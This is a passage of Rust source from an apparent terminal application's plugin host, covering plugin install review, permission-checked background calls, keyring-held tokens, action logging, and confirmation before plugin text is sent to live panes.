            }
            Msg::Tick => self.plugin_tick(Instant::now()),
            Msg::Reviewed(generation, result) => {
                // A review replaced while it was read: the newer one decides what is shown.
                if generation != self.plugins.review_generation {
                    return Task::none();
                }
                self.plugins.inspecting = false;
                let from_repo = std::mem::take(&mut self.plugins.repos.installing);
                // The review and the errors are shown on the list, not on a plugin's page.
                if let Some(dialog) = &mut self.settings_dialog {
                    dialog.plugins.show_list();
                }
                match &*result {
                    Ok(review) => {
                        let mut review = review.clone();
                        // A plugin of an export file is installed as imported.
                        if self.plugins.imported.is_some() {
                            review.origin = install::Origin::Import;
                        }
                        self.plugins.review = Some(review);
                        self.plugins.review_error = None;
                        // From a trusted source: installed at once, the review is not shown.
                        if let Some(via) = self.plugin_trusted_via() {
                            return self.plugin_install_trusted(&via);
                        }
                        if let Some(dialog) = &mut self.settings_dialog {
                            dialog.plugins.review_opened();
                        }
                        // The review is at the top of the page: it comes into view.
                        if self.plugin_page_shown() {
                            return crate::focus::scroll_into_view(
                                iced::widget::Id::new(crate::settings_ui::PAGE_SCROLL),
                                iced::widget::Id::new(settings_plugins::REVIEW_ID),
                            );
                        }
                    }
                    // A download from a repository failed: said where it was asked for.
                    Err(error) if from_repo => {
                        self.plugins.review = None;
                        self.plugins.repos.error = Some(error.clone());
                    }
                    Err(error) => {
                        self.plugins.review = None;
                        self.plugins.review_error = Some(error.clone());
                        return self.transfer_review_ended(Some(error.as_str()));
                    }
                }
                Task::none()
            }
            Msg::Changed(result) => {
                let token = self.plugins.token_notice.take();
                match &*result {
                    Ok(name) => {
                        log::info!("plugins: {name} was installed or removed");
                        if let Some(title) = token {
                            self.add_notice(fill(
                                tr("Plugin “{plugin}” needs a token: Settings → Plugins → {plugin}."),
                                &[("plugin", &title)],
                            ));
                        }
                    }
                    Err(error) => {
                        log::warn!("plugins: install or removal failed: {error}");
                        self.plugins.review_error = Some(error.clone());
                    }
                }
                // The keyring is asked again once the new list is loaded (`plugins_loaded`).
                let next = self.transfer_review_ended((*result).as_ref().err().map(String::as_str));
                Task::batch([self.reload_plugins(), next])
            }
            Msg::Dropped(path) => self.plugin_dropped(path),
            Msg::TokenStates(generation, states) => {
                // An answer to an older query (a token changed meanwhile) is dropped.
                if generation == self.plugins.token_generation {
                    self.plugins.token_states = states.iter().cloned().collect();
                }
                Task::none()
            }
            Msg::TokenDone {
                plugin,
                saved,
                result,
            } => {
                // Asked again; a problem with the new token is told again.
                self.plugins.tokens_checked = false;
                self.plugins.notes_shown.retain(|(name, _)| *name != plugin);
                match &*result {
                    Ok(()) if saved => {
                        self.show_toast(tr("Token saved in the system keyring.").to_owned());
                    }
                    Ok(()) => {}
                    Err(error) => {
                        let title = self
                            .plugins
                            .find(&plugin)
                            .map_or_else(|| plugin.clone(), |found| found.title().to_owned());
                        self.add_notice(fill(
                            tr("Plugin “{plugin}”: {error}"),
                            &[("plugin", &title), ("error", error)],
                        ));
                    }
                }
                Task::none()
            }
        }
    }

    fn plugins_loaded(&mut self, startup: &Startup) -> Task<Message> {
        if self.plugins.log.is_none() {
            let dir = crate::logging::state_dir();
            self.plugins.log = Some(actlog::ActionLog::open(dir.as_deref()).shared());
        }
        // Turned off meanwhile: the plugins are listed, none runs.
        let on = self.plugins.off.is_none();
        self.plugins.runtime = startup.runtime.clone().filter(|_| on);
        self.plugins.caller = self
            .plugins
            .runtime
            .clone()
            .map(|runtime| Arc::new(runtime) as Arc<dyn Caller>);
        self.plugins.problems.clone_from(&startup.problems);
        for problem in &startup.problems {
            log::warn!("plugins: {problem}");
            // Not only on the plugins page (shown as there): a plugin left out must not go
            // unnoticed.
            self.add_notice(fill(
                tr("Plugins: {problem}"),
                &[("problem", &plugin::shown(problem, 300))],
            ));
        }
        let now = Instant::now();
        self.plugins.list = startup
            .plugins
            .iter()
            .map(|(installed, loaded)| {
                let state = match loaded {
                    Some(Ok(())) if on => State::Running,
                    Some(Err(error)) if on => State::Failed(error.clone()),
                    _ => State::Disabled,
                };
                let mut plugin = Plugin::new(installed.clone(), state);
                if let Some(fields) = startup.fields.get(installed.name()) {
                    plugin.fields = fields.clone();
                }
                if plugin.may(Right::Status) && installed.manifest.status_interval > 0 {
                    plugin.next_status = Some(now);
                }
                if plugin.state == State::Running && installed.manifest.refresh_interval > 0 {
                    plugin.next_refresh = Some(now);
                }
                plugin
            })
            .collect();
        // A new list (a plugin installed, removed or updated with another key): the page asks
        // the keyring again about the plugins it has now.
        self.plugins.tokens_checked = false;
        for plugin in &self.plugins.list {
            match &plugin.state {
                State::Running => log::info!(
                    "plugins: {} {} loaded{}",
                    plugin.name(),
                    plugin.installed.manifest.version,
                    if plugin.installed.signed() {
                        ""
                    } else {
                        " (unsigned)"
                    }
                ),
                State::Failed(error) => {
                    log::warn!("plugins: {} could not be loaded: {error}", plugin.name())
                }
                _ => {}
            }
        }
        let failed: Vec<String> = self
            .plugins
            .list
            .iter()
            .filter_map(|plugin| match &plugin.state {
                State::Failed(error) => Some(fill(
                    tr("Plugin “{plugin}” could not be loaded: {error}"),
                    &[("plugin", plugin.title()), ("error", error)],
                )),
                _ => None,
            })
            .collect();
        for notice in failed {
            self.add_notice(notice);
        }
        // Plugin views in panes read their views again (see `plugin_view_app.rs`).
        self.plugin_views_loaded();
        // The snippets and the rule suggestions are asked for once now.
        let mut calls: Vec<(String, Call)> = Vec::new();
        for plugin in &mut self.plugins.list {
            if plugin.may(Right::Snippets) {
                calls.push((plugin.name().to_owned(), Call::Snippets));
            }
            if plugin.may_suggest_rules() {
                calls.push((plugin.name().to_owned(), Call::Rules));
            }
            if plugin.state == State::Running && plugin.installed.manifest.api >= 3 {
                calls.push((plugin.name().to_owned(), Call::Start));
                plugin.timer_busy = true;
            }
        }
        Task::batch(
            calls
                .into_iter()
                .map(|(name, call)| self.call_plugin(&name, call, None)),
        )
    }

    /// Calls plugin `name` in the background; the answer comes back as `Msg::Reply`. A command,
    /// status or refresh call of an API 2 plugin runs as a fetch exchange.
    pub(crate) fn call_plugin(
        &self,
        name: &str,
        call: Call,
        pane: Option<PaneId>,
    ) -> Task<Message> {
        let kind = match &call {
            Call::Command { .. } => Kind::Command,
            Call::Snippets => Kind::Snippets,
            Call::Refresh => Kind::Refresh,
            Call::RuleEvent(_) => Kind::RuleEvent,
            Call::Rules => Kind::Rules,
            Call::Timer { .. } | Call::Start => Kind::Timer,
            Call::Panel { .. } => Kind::Panel,
            Call::Menu { on, .. } => Kind::Menu(*on),
            Call::Hover { .. } => Kind::Hover,
            Call::CardAction { .. } => Kind::CardAction,
            Call::Enrich { .. } => Kind::Enrich,
            // Hosts are asked for by the host source, and `fetched` by the exchange, never here.
            Call::Status | Call::Hosts | Call::Fetched { .. } => Kind::Status,
        };
        let Some(job) = self.plugin_job(name, &call) else {
            return Task::none();
        };
        self.run_plugin_job(name, kind, job, pane)
    }

    /// Runs `job` of plugin `name` in the background; the answer comes back as `Msg::Reply`.
    fn run_plugin_job(
        &self,
        name: &str,
        kind: Kind,
        job: Job,
        pane: Option<PaneId>,
    ) -> Task<Message> {
        let Some(exchange) = self.job_exchange(name, job) else {
            return Task::none();
        };
        let plugin = name.to_owned();
        let load = self.plugins.generation;
        Task::perform(exchange, move |result| {
            Message::Plugin(Msg::Reply {
                plugin: plugin.clone(),
                load,
                kind,
                pane,
                result,
            })
        })
    }

    /// The whole call of `call` to plugin `name` (with the requests its answers ask for) as
    /// work for a background thread: its final answer, or why there is none. `None`: the
    /// runtime or the plugin is gone.
    pub(crate) fn plugin_exchange(
        &self,
        name: &str,
        call: &Call,
    ) -> Option<impl std::future::Future<Output = Result<Vec<u8>, CallError>> + Send + 'static>
    {
        self.job_exchange(name, self.plugin_job(name, call)?)
    }

    /// `job` of plugin `name` as work for a background thread (see `plugin_exchange`).
    fn job_exchange(
        &self,
        name: &str,
        job: Job,
    ) -> Option<impl std::future::Future<Output = Result<Vec<u8>, CallError>> + Send + 'static>
    {
        let caller = self.plugins.caller.clone()?;
        let net = self.plugins.net.clone();
        let secrets = (!job.secrets.is_empty()).then(|| self.plugins.store());
        let notes = self.plugins.notes.clone();
        let log = self.plugins.log.clone();
        let owner = name.to_owned();
        Some(async move {
            updater::blocking(move || {
                let fetcher = (!job.hosts.is_empty()).then(|| net.get_or_init(new_fetcher).clone());
                let ran = exchange::execute(
                    job,
                    caller.as_ref(),
                    fetcher.as_deref(),
                    secrets.as_deref(),
                    log.as_ref(),
                );
                if !ran.notes.is_empty() {
                    notes
                        .lock()
                        .unwrap_or_else(|poisoned| poisoned.into_inner())
                        .extend(ran.notes.into_iter().map(|note| (owner.clone(), note)));
                }
                ran.result
            })
            .await
            .unwrap_or(Err(CallError::Crashed))
        })
    }

    /// The call of `call` to plugin `name` as a job for the exchange (a snippets call, or one of an
    /// API 1 plugin, is one call there).
    pub(crate) fn plugin_job(&self, name: &str, call: &Call) -> Option<Job> {
        let plugin = self.plugins.find(name)?;
        let api = plugin.installed.manifest.api;
        let lang = crate::i18n::language();
        // A call that cannot fetch is made once, as for an API 1 plugin.
        let (origin, api, hosts) = match call.fetch_origin() {
            Some(origin) => (origin, api, plugin.approved_hosts()),
            None => (FetchFor::Status, 1, Vec::new()),
        };
        let manifest = &plugin.installed.manifest;
        let channels = self.plugins.channels_for(plugin);
        let secrets = if hosts.is_empty() {
            Vec::new()
        } else {
            let key = secret::key_attr(plugin.installed.key.as_deref());
            manifest
                .tokens()
                .into_iter()
                .map(|(which, spec)| {
                    let slot = secret::slot(name, which.setting());
                    let secret = exchange::Secret {
                        header: spec.header.clone(),
                        prefix: spec.prefix.clone(),
                        hosts: spec.hosts.clone(),
                        key: key.clone(),
                        slot,
                    };
                    (which, secret)
                })
                .collect()
        };
        let settings = plugin.fields.json.clone();
        let git = self.plugin_pane_git(plugin, call);
        Some(Job {
            plugin: name.to_owned(),
            api,
            lang,
            origin,
            command: match call {
                Call::Command { id, .. } => Some(id.clone()),
                // A sidebar's `fetched` calls name the sidebar (`api::request_json_git`).
                Call::Panel { panel, .. } => Some(panel.clone()),
                _ => None,
            },
            request: api::request_fitted_git(
                &without_secrets(call),
                manifest.api,
                lang,
                channels,
                settings.as_deref(),
                git.as_ref(),
            ),
            timeout: CALL_TIMEOUT,
            hosts,
            budget: plugin::net::exchange_budget(api),
            cancel: plugin.cancel.clone(),
            limiter: plugin.net_limit.clone(),
            secrets,
            settings,
            transfer: manifest.transfer,
        })
    }

    /// The Git repository of the focused pane for `plugin`'s `call`: only with the right
    /// `pane.git` (API 2), in `command`, `status` and `refresh` calls, and only what the Git info
    /// found for a local pane (nothing while it is switched off). Each hand-over is in the
    /// action log.
    fn plugin_pane_git(&self, plugin: &Plugin, call: &Call) -> Option<api::PaneGit> {
        if plugin.installed.manifest.api < 2
            || !plugin.may(Right::PaneGit)
            || !matches!(call, Call::Command { .. } | Call::Status | Call::Refresh)
            || !self.settings.terminal.git_info
        {
            return None;
        }
        let pane = self.focused();
        let git = api::PaneGit::of(pane.git_info()?);
        self.plugins
            .record(plugin.name(), Right::PaneGit, Some(pane.id), Outcome::Ok);
        Some(git)
    }

    /// The host sources of the running plugins with the right `hosts` (quick connect).
    pub(crate) fn plugin_host_sources(&self) -> Vec<Box<dyn hosts::HostSource>> {
        let Some(caller) = &self.plugins.caller else {
            return Vec::new();
        };
        self.plugins
            .list
            .iter()
            .filter(|plugin| plugin.may(Right::Hosts))
            .map(|plugin| {
                Box::new(
                    plugin::source::PluginSource::new(
                        plugin.name(),
                        plugin.installed.manifest.api,
                        plugin.title(),
                        caller.clone(),
                        self.plugins.log.clone(),
                    )
                    .reading(self.plugins.board.clone(), plugin.readable())
                    .with_settings(plugin.fields.json.clone())
                    .with_outcomes(self.plugins.host_outcomes.clone()),
                ) as Box<dyn hosts::HostSource>
            })
            .collect()
    }

    /// The snippet `name` of plugin `plugin`, while it may offer snippets.
    pub(crate) fn plugin_snippet(&self, plugin: &str, name: &str) -> Option<snippets::Snippet> {
        self.plugins
            .find(plugin)
            .filter(|plugin| plugin.may(Right::Snippets))?
            .snippets
            .iter()
            .find(|snippet| snippet.name == name)
            .cloned()
    }

    /// The commands of the running plugins with the right `palette`, for the palette.
    pub(crate) fn plugin_palette_commands(&self) -> Vec<palette_entries::PluginCommandInfo> {
        let lang = crate::i18n::language();
        self.plugins
            .list
            .iter()
            .filter(|plugin| plugin.may(Right::Palette))
            .flat_map(|plugin| {
                plugin
                    .installed
                    .manifest
                    .commands
                    .iter()
                    .map(move |command| palette_entries::PluginCommandInfo {
                        plugin: plugin.name().to_owned(),
                        plugin_title: plugin.title().to_owned(),
                        id: command.id.clone(),
                        title: command.title_in(lang).to_owned(),
                        powerful: palette_entries::Powerful::of(
                            plugin.installed.manifest.api,
                            &plugin.installed.grants.rights,
                        ),
                        panel: false,
                    })
            })
            .chain(self.plugin_panel_entries())
            .collect()
    }

    /// The snippets of the running plugins with the right `snippets`: their name, the plugin's
    /// name and title, and the snippet.
    pub(crate) fn plugin_snippets(&self) -> Vec<(&str, &str, &snippets::Snippet)> {
        self.plugins
            .list
            .iter()
            .filter(|plugin| plugin.may(Right::Snippets))
            .flat_map(|plugin| {
                plugin
                    .snippets
                    .iter()
                    .map(move |snippet| (plugin.name(), plugin.title(), snippet))
            })
            .collect()
    }

    /// Runs the command `command` of plugin `name` (from the palette). With the right
    /// `screen.read` the plugin gets what the focused pane shows.
    pub(crate) fn run_plugin_command(&mut self, name: &str, command: &str) -> Task<Message> {
        let Some(plugin) = self.plugins.find(name) else {
            return Task::none();
        };
        if !plugin.may(Right::Palette)
            || !plugin
                .installed
                .manifest
                .commands
                .iter()
                .any(|def| def.id == command)
        {
            self.plugins
                .record(name, Right::Palette, None, Outcome::Refused);
            return Task::none();
        }
        if plugin.busy {
            let text = fill(
                tr("Plugin “{plugin}” is still busy."),
                &[("plugin", plugin.title())],
            );
            self.show_toast(text);
            return Task::none();
        }
        let reads = plugin.may(Right::ScreenRead);
        let pane = self.focused();
        let id = pane.id;
        // The console of an SSH tunnel is never handed to plugins (as rules leave it out).
        let context = (reads && !pane.is_tunnel() && !pane.is_plugin_view()).then(|| Context {
            screen: pane.session.screen_text(api::MAX_SCREEN),
            selection: pane.session.copy_text(false),
            live: pane.live,
            host: pane.host.clone(),
        });
        if context.is_some() {
            self.plugins
                .record(name, Right::ScreenRead, Some(id), Outcome::Ok);
        }
        if let Some(plugin) = self.plugins.find_mut(name) {
            plugin.busy = true;
        }
        let call = Call::Command {
            id: command.to_owned(),
            context,
        };
        self.call_plugin(name, call, Some(id))
    }

    fn plugin_reply(
        &mut self,
        name: &str,
        kind: Kind,
        pane: Option<PaneId>,
        result: Result<Vec<u8>, CallError>,
    ) -> Task<Message> {
        let Some(plugin) = self.plugins.find_mut(name) else {
            return Task::none();
        };
        let declined = kind == Kind::Command && std::mem::take(&mut plugin.file_declined);
        match kind {
            Kind::Command | Kind::Menu(_) | Kind::CardAction | Kind::Enrich => plugin.busy = false,
            Kind::Status => plugin.status_busy = false,
            Kind::Refresh => plugin.refresh_busy = false,
            Kind::RuleEvent => plugin.rule_busy = false,
            Kind::Timer => plugin.timer_busy = false,
            Kind::Snippets | Kind::Rules | Kind::Panel | Kind::Hosts | Kind::Hover => {}
        }
        // Suspended or switched off meanwhile: the answer is dropped.
        if plugin.state != State::Running {
            return Task::none();
        }
        let title = plugin.title().to_owned();
        let right = plugin.log_right(kind);
        let plugin_api = plugin.installed.manifest.api;
        let min = plugin.installed.manifest.timer_min_interval;
        let screen = plugin.may(Right::ScreenRead);
        let panels: Vec<String> = plugin
            .installed
            .manifest
            .panels
            .iter()
            .map(|panel| panel.id.clone())
            .collect();
        let answer = match result {
            Ok(bytes) => file::ask_of(plugin_api, kind, false, &bytes).and_then(|ask| {
                if declined && ask.is_some() {
                    return Err(OutputError::Invalid(
                        tr("the answer to a cancelled file dialog may not ask for a file again")
                            .to_owned(),
                    ));
                }
                let output =
                    api::parse_output_with(&kind.call(), &bytes, name, &title, plugin_api, screen)?;
                // API 5: `open_panel` names one of its own sidebars, else the answer is refused.
                if let Output::Actions(actions) = &output {
                    let undeclared = |id: &String| !panels.iter().any(|panel| panel == id);
                    let unknown = actions
                        .iter()
                        .any(|action| matches!(action, Action::OpenPanel { id } if undeclared(id)));
                    if unknown {
                        return Err(OutputError::Invalid(
                            tr("the answer opens a sidebar the manifest does not declare")
                                .to_owned(),
                        ));
                    }
                    let unknown = actions.iter().any(
                        |action| matches!(action, Action::RefreshPanel { id } if undeclared(id)),
                    );
                    if unknown {
                        return Err(OutputError::Invalid(
                            tr("the answer refreshes a sidebar the manifest does not declare")
                                .to_owned(),
                        ));
                    }
                }
                // API 3: the timers it starts, changes or stops (an answer that gets them wrong is
                // refused whole, as any other).
                if plugin_api >= 3 {
                    let specs = crate::plugin::timer::parse(&bytes, min)?;
                    if let Some(plugin) = self.plugins.find_mut(name) {
                        plugin.timers.apply(specs, Instant::now())?;
                    }
                }
                // API 4: the badges it names for hosts (a broken one refuses the answer).
                // and its entries for the title bar.
                let (badges, status_bar) = if plugin_api >= 4 {
                    (
                        crate::plugin::extend::parse_badges(&bytes, plugin_api)?,
                        crate::plugin::extend::parse_status_bar(&bytes, plugin_api)?,
                    )
                } else {
                    (None, None)
                };
                Ok((output, ask, badges, status_bar))
            }),
            // The user took back a server or the token meanwhile: no failure, nothing to tell.
            Err(CallError::Cancelled) => {
                self.plugins.record(name, right, pane, Outcome::Refused);
                log::info!("plugins: a call of {name} ended: its requests were stopped");
                return Task::none();
            }
            Err(error) => {
                let failure = error.is_plugin_failure();
                return self.plugin_failed(name, kind, pane, &error.message(), failure);
            }
        };
        match answer {
            Ok((output, ask, badges, status_bar)) => {
                if let Some(plugin) = self.plugins.find_mut(name) {
                    plugin.failures.record(false);
                }
                let shown = self.plugin_output(name, kind, pane, output);
                if let Some(badges) = badges {
                    self.plugin_badges(name, badges);
                }
                if let Some(entries) = status_bar {
                    self.plugin_status_bar(name, entries);
                }
                match ask {
                    Some(ask) => Task::batch([shown, self.plugin_file_ask(name, pane, ask)]),
                    None => shown,
                }
            }
            Err(error) => {
                let failure = matches!(error, OutputError::Invalid(_));
                self.plugin_failed(name, kind, pane, &error.message(), failure)
            }
        }
    }

    /// A call failed. A command tells the user why; repeated failures of the plugin itself (a
    /// trap, no fuel left, invalid answers) suspend it.
    pub(crate) fn plugin_failed(
        &mut self,
        name: &str,
        kind: Kind,
        pane: Option<PaneId>,
        error: &str,
        failure: bool,
    ) -> Task<Message> {
        let Some(right) = self.plugins.find(name).map(|plugin| plugin.log_right(kind)) else {
            return Task::none();
        };
        self.plugins.record(name, right, pane, Outcome::Failed);
        log::warn!("plugins: a call of {name} failed: {error}");
        let Some(plugin) = self.plugins.find_mut(name) else {
            return Task::none();
        };
        let title = plugin.title().to_owned();
        // Only the plugin's own failures count (a full queue or a call that never ran says nothing).
        let suspend = failure && plugin.failures.record(true);
        if suspend {
            plugin.state = State::Suspended;
            plugin.busy = false;
            plugin.status_busy = false;
            plugin.next_status = None;
            plugin.refresh_busy = false;
            plugin.next_refresh = None;
            plugin.rule_busy = false;
            plugin.timers.clear();
            plugin.timer_busy = false;
            plugin.cancel_exchanges();
            plugin.snippets.clear();
            plugin.rule_suggestions.clear();
            plugin.ext.settings_footer = None;
            if let Some(runtime) = &self.plugins.runtime {
                runtime.unload(name);
            }
            self.plugins.board().clear_plugin(name);
            self.plugins.record(name, right, None, Outcome::Suspended);
            log::warn!("plugins: {name} was suspended after repeated errors");
            self.add_notice(fill(
                tr("Plugin “{plugin}” was stopped after repeated errors: {error}"),
                &[("plugin", &title), ("error", error)],
            ));
        } else if matches!(kind, Kind::Command | Kind::Menu(_) | Kind::CardAction)
            && plugin.installed.manifest.api >= 3
        {
            // API 3 shows notices on their own: an error stays an error, marked as one.
            self.plugin_error_notice(name, &title, error);
        } else if kind == Kind::Command {
            self.show_toast(fill(
                tr("Plugin “{plugin}”: {error}"),
                &[("plugin", &title), ("error", error)],
            ));
        }
        Task::none()
    }

    fn plugin_output(
        &mut self,
        name: &str,
        kind: Kind,
        pane: Option<PaneId>,
        output: Output,
    ) -> Task<Message> {
        let mut tasks = Vec::new();
        match output {
            Output::Snippets { snippets, dropped } => {
                let Some(plugin) = self
                    .plugins
                    .find_mut(name)
                    .filter(|plugin| plugin.may(Right::Snippets))
                else {
                    self.plugins
                        .record(name, Right::Snippets, None, Outcome::Refused);
                    return Task::none();
                };
                let count = snippets.len();
                plugin.snippets = snippets;
                self.plugins
                    .record_count(name, Right::Snippets, None, Outcome::Ok, Some(count));
                if dropped > 0 {
                    self.plugins.record_count(
                        name,
                        Right::Snippets,
                        None,
                        Outcome::Refused,
                        Some(dropped),
                    );
                }
            }
            Output::Rules {
                suggestions,
                dropped,
            } => self.plugin_rule_suggestions(name, suggestions, dropped),
            // Hosts are only asked for by the host source.
            Output::Hosts { .. } => {}
            Output::Actions(actions) => {
                if matches!(kind, Kind::Command | Kind::Menu(_) | Kind::CardAction) {
                    self.plugins.record(name, kind.right(), pane, Outcome::Ok);
                }
                for action in actions {
                    match action {
                        Action::Status { text, secs } => self.plugin_status(name, text, secs),
                        Action::Send { to, text, enter } => {
                            self.plugin_send(name, pane, to, &text, enter);
                        }
                        Action::Publish { channel, data } => {
                            self.plugin_publish(name, &channel, data);
                        }
                        Action::Notice(notice) => self.plugin_notice(name, notice),
                        Action::Header(header) => self.plugin_header(name, header),
                        Action::Notify(desktop) => self.plugin_notify(name, desktop),
                        // API 5: `parse_output` lets it only into answers the user started, and
                        // `plugin_reply` refused a sidebar the manifest does not declare. The
                        // user did not ask for the sidebar itself: the answer to its `open` only
                        // shows it (a command and a sidebar never call each other without end).
                        Action::OpenPanel { id } => {
                            tasks.push(self.open_plugin_panel_unasked(name, &id));
                        }
                        Action::SettingsFooter(footer) => {
                            self.plugin_settings_footer(name, footer);
                        }
                        Action::RefreshPanel { id } => {
                            tasks.push(self.plugin_refresh_panel(name, &id));
                        }
                    }
                }
            }
        }
        Task::batch(tasks)
    }

    /// Keeps the rules plugin `name` suggests. A channel rule is kept only for a channel the
    /// plugin may read now (its own, or one the user approved with the right `channel.read`).
    fn plugin_rule_suggestions(
        &mut self,
        name: &str,
        suggestions: Vec<crate::rules_suggest::Suggestion>,
        mut dropped: usize,
    ) {
        let Some(plugin) = self
            .plugins
            .find_mut(name)
            .filter(|plugin| plugin.may_suggest_rules())
        else {
            self.plugins
                .record(name, Right::RuleSuggest, None, Outcome::Refused);
            return;
        };
        let readable = plugin.readable();
        let total = suggestions.len();
        let kept: Vec<_> = suggestions
            .into_iter()
            .filter(|suggestion| {
                suggestion
                    .channel()
                    .is_none_or(|channel| readable.contains(channel))
            })
            .collect();
        dropped += total - kept.len();
        let count = kept.len();
        plugin.rule_suggestions = kept;
        let title = plugin.title().to_owned();
        self.plugins
            .record_count(name, Right::RuleSuggest, None, Outcome::Ok, Some(count));
        if dropped > 0 {
            self.plugins.record_count(
                name,
                Right::RuleSuggest,
                None,
                Outcome::Refused,
                Some(dropped),
            );
        }
        self.rules_suggestions_changed(name, &title);
    }

    /// Shows a plugin's hint in the header of every window for `secs` seconds.
    fn plugin_status(&mut self, name: &str, text: String, secs: u32) {
        let now = Instant::now();
        let Some(plugin) = self
            .plugins
            .find_mut(name)
            .filter(|plugin| plugin.may(Right::Status))
        else {
            self.plugins
                .record(name, Right::Status, None, Outcome::Refused);
            return;
        };
        if !plugin.status.allow(now) {
            self.plugins
                .record(name, Right::Status, None, Outcome::RateLimited);
            return;
        }
        let hint = Hint {
            text,
            tip: fill(tr("Plugin: {plugin}"), &[("plugin", plugin.title())]),
            until: now + Duration::from_secs(u64::from(secs)),
        };
        for win in self.windows_mut() {
            win.plugin_hint = Some(hint.clone());
        }
        self.plugins.record(name, Right::Status, None, Outcome::Ok);
    }

    /// Hands plugin `name` an event of a rule (right `rule.events`). The command and the values
    /// only go to a plugin that may read the screen, channel data only to one that may read the
    /// channel. Err: why not.
    pub(crate) fn plugin_rule_event(
        &mut self,
        name: &str,
        event: api::RuleEvent,
        pane: Option<PaneId>,
    ) -> Result<Task<Message>, rules::runtime::Outcome> {
        use rules::runtime::Outcome as Fired;
        let Some(plugin) = self
            .plugins
            .find_mut(name)
            .filter(|plugin| plugin.may(Right::RuleEvents))
        else {
            let outcome = if self.plugins.find(name).is_some() {
                self.plugins
                    .record(name, Right::RuleEvents, pane, Outcome::Refused);
                Fired::Refused
            } else {
                Fired::Gone
            };
            return Err(outcome);
        };
        let Some(event) = plugin.rule_event_for(event) else {
            // A rule is no way around the approval of a channel.
            self.plugins
                .record(name, Right::RuleEvents, pane, Outcome::Refused);
            return Err(Fired::Refused);
        };
        if plugin.rule_busy {
            self.plugins
                .record(name, Right::RuleEvents, pane, Outcome::Refused);
            return Err(Fired::Refused);
        }
        if !plugin.rule_events.allow(Instant::now()) {
            self.plugins
                .record(name, Right::RuleEvents, pane, Outcome::RateLimited);
            return Err(Fired::RateLimited);
        }
        plugin.rule_busy = true;
        self.plugins
            .record(name, Right::RuleEvents, pane, Outcome::Ok);
        Ok(self.call_plugin(name, Call::RuleEvent(Box::new(event)), pane))
    }

    /// Keeps what plugin `name` published in its channel `channel` (its short name), with the
    /// right `channel.publish`, at most one value in ten seconds per channel. Logged with its size.
    pub(crate) fn plugin_publish(&mut self, name: &str, channel: &str, data: serde_json::Value) {
        let Some(plugin) = self
            .plugins
            .find(name)
            .filter(|plugin| plugin.may(Right::ChannelPublish))
        else {
            self.plugins
                .record(name, Right::ChannelPublish, None, Outcome::Refused);
            return;
        };
        // A rule that watches the channel gets the data too (a copy only then).
        let id = format!("{name}.{channel}");
        let watched = self
            .rules
            .engine
            .watches_channel(&id)
            .then(|| serde_json::to_string(&data).unwrap_or_default());
        let result = self.plugins.board().publish(
            &plugin.installed.manifest,
            channel,
            data,
            Instant::now(),
            crate::clock::now_secs(),
        );
        let (outcome, count) = match result {
            Ok(bytes) => {
                if let Some(data) = watched {
                    self.rules
                        .queue(rules_app::Queued::Channel { channel: id, data });
                }
                (Outcome::Ok, Some(bytes))
            }
            Err(PublishError::RateLimited) => (Outcome::RateLimited, None),
            Err(PublishError::Undeclared | PublishError::TooLarge) => (Outcome::Refused, None),
        };
        self.plugins
            .record_count(name, Right::ChannelPublish, None, outcome, count);
    }

    /// Types `text` for plugin `name` into the pane `pane` (the one active when its command
    /// started) or the next one of its tab. One pane that is not live gets it at once; a live pane
    /// or several panes (broadcast) only after the live host confirmation.
    fn plugin_send(
        &mut self,
        name: &str,
        pane: Option<PaneId>,
        to: SendTo,
        text: &str,
        enter: bool,
    ) {
        let now = Instant::now();
        let Some(plugin) = self
            .plugins
            .find_mut(name)
            .filter(|plugin| plugin.may(Right::PaneSend))
        else {
            self.plugins
                .record(name, Right::PaneSend, pane, Outcome::Refused);
            return;
        };
        let sender = plugin.sender();
        let target = pane.and_then(|id| self.plugin_target(id, to));
        let Some(target) = target else {
            self.plugins
                .record(name, Right::PaneSend, pane, Outcome::Refused);
            return;
        };
        // Checked again here: the answer is not trusted.
        if !api::send_text_ok(text) {
            self.plugins
                .record(name, Right::PaneSend, Some(target), Outcome::Refused);
            return;
        }
        let Some(plugin) = self.plugins.find_mut(name) else {
            return;
        };
        if !plugin.sends.allow(now) {
            self.plugins
                .record(name, Right::PaneSend, Some(target), Outcome::RateLimited);
            return;
        }
        // One question at a time: nothing is typed while another one is open.
        if self.w.pending_run.is_some()
            || self.w.pending_paste.is_some()
            || self.w.snippet_card.is_some()
            || self.w.snippet_scope_confirm.is_some()
            || self.w.link_confirm.is_some()
        {
            self.plugins
                .record(name, Right::PaneSend, Some(target), Outcome::Refused);
            self.show_toast(fill(
                tr("Plugin “{plugin}” wanted to send text while a question was open."),
                &[("plugin", &sender.title)],
            ));
            return;
        }
        let origin = Origin::Plugin(target, enter);
        let targets = self.input_targets(origin);
        // A question in another window may hold some of the targets (a broadcast spans windows).
        if targets.is_empty() || self.held_elsewhere(&targets) {
            self.plugins
                .record(name, Right::PaneSend, Some(target), Outcome::Refused);
            return;
        }
        // The targets can be in any window: the question names all of them.
        let live = targets
            .iter()
            .any(|id| self.any_pane(*id).is_some_and(|pane| self.guard_live(pane)));
        if live || targets.len() > 1 {
            let hosts = targets
                .iter()
                .filter_map(|id| self.any_pane(*id))
                .map(Self::pane_label)
                .collect();
            self.w.menu = None;
            self.w.profile_menu = None;
            self.w.pending_run = Some(guard::PendingRun {
                origin,
                bytes: text.as_bytes().to_vec(),
                targets,
                warning: guard::LiveWarning {
                    line: first_line(text),
                    rule: String::new(),
                    hosts,
                    uncertain: false,
                    plugin: Some(sender),
                    from_rule: None,
                    after_rule: None,
                },
            });
            // Cancel (the first button) has the focus; Enter keeps cancelling.
            self.w.confirm_focus = crate::focus::Ring::starting_at(0);
            crate::focus::clear(crate::focus::Scope::RunConfirm);
            self.plugins
                .record(name, Right::PaneSend, Some(target), Outcome::Held);
            return;
        }
        self.deliver(&targets, text.as_bytes(), origin);
        self.plugins
            .record(name, Right::PaneSend, Some(target), Outcome::Sent);
    }

    /// A snippet of plugin `name` whose `text` holds a line break, about to go to the panes a
    /// snippet from `source` reaches: a shell without bracketed paste runs each line as it
    /// arrives, and the palette shows only the snippet's name. So it is held for the
    /// confirmation of a plugin's text, which shows all of it, whatever the panes are (live or
    /// not, one or more). Nothing is sent while another question is open, or when the plugin
    /// is gone.
    pub(crate) fn hold_plugin_snippet(
        &mut self,
        name: &str,
        source: PaneId,
        text: &str,
        enter: bool,
    ) {
        let Some(sender) = self.plugins.find(name).map(Plugin::sender) else {
            return;
        };
        if self.w.pending_run.is_some() {
            return;
        }
        // What a paste would send: the control characters it never sends are dropped first.
        let text: String = text
            .chars()
